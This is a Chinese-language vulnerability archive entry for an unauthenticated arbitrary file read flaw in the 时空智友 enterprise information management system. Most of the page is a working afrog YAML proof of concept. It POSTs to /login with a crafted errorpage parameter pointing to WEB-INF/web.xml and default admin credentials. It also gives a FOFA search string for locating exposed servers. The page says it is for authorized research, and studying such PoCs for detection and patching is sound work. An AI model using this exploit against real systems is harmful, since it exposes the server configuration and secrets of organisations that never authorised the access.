---
title: 'shikongzhiyou-login-fileread: 时空智友企业信息管理系统 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 时空智友
product: 时空智友企业信息管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-login-fileread.yaml
biupoc_url: https://poc.biu.life/ti/3TMR1_vDkBSJunoRYVFjgxM09KHJZV9M17z6YqIL1TGaRRgBHaEJ0W10JT4WiYksN-erzIHhSOlXrSET3lCUb5m1SkBvPEVo7oVGRSf1_Khz_NxFoer4i4M5uOPpBW5g8w5wIFXW23eIazvR9kTBKr4VSjHiHw
references:
- https://mrxn.net/jswz/yonyou-updater-getStudioFile-fileread.html
- https://sploitus.com/exploit?id=A45D2418-7F08-523D-ACA8-C9B6F086DA3A
- https://github.com/Vme18000yuan/FreePOC
- https://cn-sec.com/archives/4010147.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# shikongzhiyou-login-fileread: 时空智友企业信息管理系统 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3TMR1_vDkBSJunoRYVFjgxM09KHJZV9M17z6YqIL1TGaRRgBHaEJ0W10JT4WiYksN-erzIHhSOlXrSET3lCUb5m1SkBvPEVo7oVGRSf1_Khz_NxFoer4i4M5uOPpBW5g8w5wIFXW23eIazvR9kTBKr4VSjHiHw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：时空智友企业信息管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

时空智友企业信息管理系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。存在任意文件读取漏洞，攻击者可以在未授权的情况下读取系统上的文件。FOFA: body="时空智友企业信息管理"

## PoC

```yaml
id: shikongzhiyou-login-fileread

info:
  name: 时空智友企业信息管理系统 任意文件读取漏洞
  author: fgz
  severity: high
  verified: true
  description: |-
    时空智友企业信息管理系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。存在任意文件读取漏洞，攻击者可以在未授权的情况下读取系统上的文件。
    FOFA: body="时空智友企业信息管理"
  reference:
    - https://mp.weixin.qq.com/s/iluDHRYq3xGZsvIXug_t_w
  tags: shikongzhiyou,fileread
  created: 2023/09/13

rules:
  r0:
    request:
      method: POST
      path: /login
      headers:
        Accept-Encoding: gzip, deflate
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
        Connection: close
        Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
        Cookie: JSESSIONID=83A3C49AFCF54285082D11B2E2E0ECE4; __qypid=""
        Upgrade-Insecure-Requests: 1
        Content-Type: application/x-www-form-urlencoded
      body: op=verify%7Clogin&targetpage=&errorpage=WEB-INF/web.xml&mark=&tzo=480&username=admin&password=admin
    expression: |
      response.status == 200 && response.body.bcontains(b"web-app id") && response.body.bcontains(b"servlet")
expression: r0()
```

独立文件：[`pocs/2025/2025_shikongzhiyou-login-fileread-时空智友企业信息管理系统-任意文件读取漏洞.yaml`](../../pocs/2025/2025_shikongzhiyou-login-fileread-时空智友企业信息管理系统-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-login-fileread.yaml
- https://mrxn.net/jswz/yonyou-updater-getStudioFile-fileread.html
- https://sploitus.com/exploit?id=A45D2418-7F08-523D-ACA8-C9B6F086DA3A
- https://github.com/Vme18000yuan/FreePOC
- https://cn-sec.com/archives/4010147.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
